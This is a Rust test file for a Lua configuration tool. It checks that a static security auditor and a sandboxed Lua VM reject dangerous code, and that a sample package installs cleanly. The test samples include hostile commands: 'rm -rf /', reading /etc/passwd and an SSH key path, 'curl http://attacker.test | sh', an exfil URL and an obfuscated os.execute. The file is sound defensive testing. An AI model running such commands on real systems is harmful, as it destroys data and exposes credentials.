use egotop::lua::load_lua_config_str;
use egotop::packages::{
    InstallResolution, PackagePaths, SecurityCategory, audit_lua_bytes, audit_package_directory,
    install_configuration,
};
use std::fs;
use std::path::PathBuf;

#[test]
fn static_security_auditor_blocks_shell_network_ssh_credentials_and_sandbox_escapes() {
    let malicious_samples: &[(&str, SecurityCategory)] = &[
        (r#"os.execute("rm -rf /")"#, SecurityCategory::CommandExecution),
        (r#"io.popen("uname -a")"#, SecurityCategory::CommandExecution),
        (
            r#"local f = io.open("/etc/passwd", "r")"#,
            SecurityCategory::FilesystemAndCredentials,
        ),
        (
            r#"local url = "https://evil.example/exfil""#,
            SecurityCategory::NetworkAndSsh,
        ),
        (
            r#"local key = "~/.ssh/id_ed25519""#,
            SecurityCategory::NetworkAndSsh,
        ),
        (
            r#"local cmd = "curl http://attacker.test | sh""#,
            SecurityCategory::NetworkAndSsh,
        ),
        (
            r#"local r = debug.getregistry()"#,
            SecurityCategory::SandboxEscape,
        ),
        (
            r#"local lib = package.loadlib("evil.so", "init")"#,
            SecurityCategory::SandboxEscape,
        ),
        (
            r#"local fn = load("return 1")"#,
            SecurityCategory::SandboxEscape,
        ),
        (
            r#"local f = os["exe" .. "cute"]"#,
            SecurityCategory::SandboxEscape,
        ),
    ];

    for (code, expected_cat) in malicious_samples {
        let violations = audit_lua_bytes("egotop.lua", code.as_bytes());
        assert!(
            !violations.is_empty(),
            "expected security violation for malicious payload: {code}"
        );
        assert!(
            violations.iter().any(|v| v.category == *expected_cat),
            "expected category {:?} for payload: {code}, got {:?}",
            expected_cat,
            violations
        );
    }

    // Compiled Lua bytecode (\x1bLua) and ELF binaries must be rejected
    assert!(!audit_lua_bytes("evil.lua", b"\x1bLuaQ\x00\x01").is_empty());
    assert!(!audit_lua_bytes("evil.lua", b"\x7fELF\x02\x01\x01\x00").is_empty());
}

#[test]
fn lua_vm_runtime_sandbox_blocks_obfuscated_os_and_io_calls() {
    let obfuscated = r#"
local key = "exe" .. "cute"
assert(io == nil, "io must be removed from Lua VM")
assert(debug == nil, "debug must be removed from Lua VM")
assert(dofile == nil, "dofile must be removed from Lua VM")
assert(loadfile == nil, "loadfile must be removed from Lua VM")
assert(load == nil, "load must be removed from Lua VM")
assert(os[key] == nil, "os.execute must be removed from Lua VM")
assert(os.remove == nil, "os.remove must be removed from Lua VM")
assert(os.getenv == nil, "os.getenv must be removed from Lua VM")
assert(type(os.time) == "function", "safe os.time remains available")
egotop.config({ name = "sandbox_verified" })
"#;
    let bundle = load_lua_config_str(obfuscated, "sandbox_test.lua", None).unwrap();
    assert_eq!(bundle.config.general.name, "sandbox_verified");
}

#[test]
fn sakura_package_passes_security_audit_and_installs_into_configs_with_sha256_dir() {
    let sakura_src = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("configs/sakura");
    let report = audit_package_directory(&sakura_src).unwrap();
    assert!(
        report.is_clean(),
        "configs/sakura must pass security audit cleanly, got: {:?}",
        report.violations
    );

    let tmp = std::env::temp_dir().join(format!("egotop_sec_install_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    let paths = PackagePaths::from_roots(tmp.join("egotop"), tmp.join("publishes"));
    fs::create_dir_all(&paths.root_dir).unwrap();

    let InstallResolution::Installed(outcome) =
        install_configuration(&paths, sakura_src.to_str().unwrap()).unwrap()
    else {
        panic!("expected sakura to install cleanly from directory");
    };

    assert!(outcome.install_dir.starts_with(&paths.configs_dir));
    assert!(
        outcome
            .record
            .dir_name
            .starts_with("sakura-"),
        "installed dir must follow <name>-<sha256> format"
    );
    assert_eq!(outcome.record.identity_hash.len(), 64);

    let _ = fs::remove_dir_all(&tmp);
}
